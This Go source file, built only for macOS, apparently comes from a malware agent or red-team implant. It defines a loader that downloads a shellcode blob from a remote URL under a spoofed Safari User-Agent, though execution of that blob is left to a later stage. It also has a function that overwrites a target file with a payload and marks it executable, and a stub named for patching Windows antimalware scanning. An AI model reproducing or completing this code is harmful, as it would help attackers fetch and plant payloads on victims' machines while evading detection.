//go:build darwin

package main

import (
	"errors"
	"fmt"
	"io"
	"net/http"
	"os"
	"path/filepath"
	"time"
)

// executeLoader downloads a shellcode blob on macOS. Reflective native
// execution is intentionally delegated to a future signed loader stage;
// keeping the helper present makes the Go agent build for darwin/arm64
// without CGO or a macOS cross compiler.
func executeLoader(shellcodeURL string) {
	shellcode, err := readShellcodeFromURL(shellcodeURL)
	if err != nil {
		fmt.Printf("Error downloading shellcode: %v\n", err)
		return
	}
	if len(shellcode) == 0 {
		fmt.Printf("Error: No shellcode bytes found\n")
		return
	}
	fmt.Printf("Downloaded %d bytes of shellcode (darwin loader stage required)\n", len(shellcode))
}

func readShellcodeFromURL(url string) ([]byte, error) {
	client := &http.Client{Timeout: 15 * time.Second}
	req, err := http.NewRequest("GET", url, nil)
	if err != nil {
		return nil, fmt.Errorf("error creating request: %v", err)
	}
	req.Header.Set("User-Agent", "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_0) AppleWebKit/605.1.15 Safari/605.1.15")
	req.Header.Set("Accept", "text/plain")
	resp, err := client.Do(req)
	if err != nil {
		return nil, fmt.Errorf("error connecting: %v", err)
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		return nil, fmt.Errorf("HTTP error: %d", resp.StatusCode)
	}
	const maxShellcodeSize = 2 << 20
	body, err := io.ReadAll(io.LimitReader(resp.Body, maxShellcodeSize))
	if err != nil {
		return nil, fmt.Errorf("error reading body: %v", err)
	}
	return body, nil
}

func overWrite(targetPath, payloadPath string) error {
	if targetPath == "" || payloadPath == "" {
		return errors.New("overwrite requires target and payload paths")
	}
	data, err := os.ReadFile(payloadPath)
	if err != nil {
		return err
	}
	dir := filepath.Dir(targetPath)
	if err := os.MkdirAll(dir, 0o755); err != nil {
		return err
	}
	return os.WriteFile(targetPath, data, 0o755)
}

func patchAMSI() error {
	fmt.Println("patchAMSI not implemented on macOS")
	return nil
}
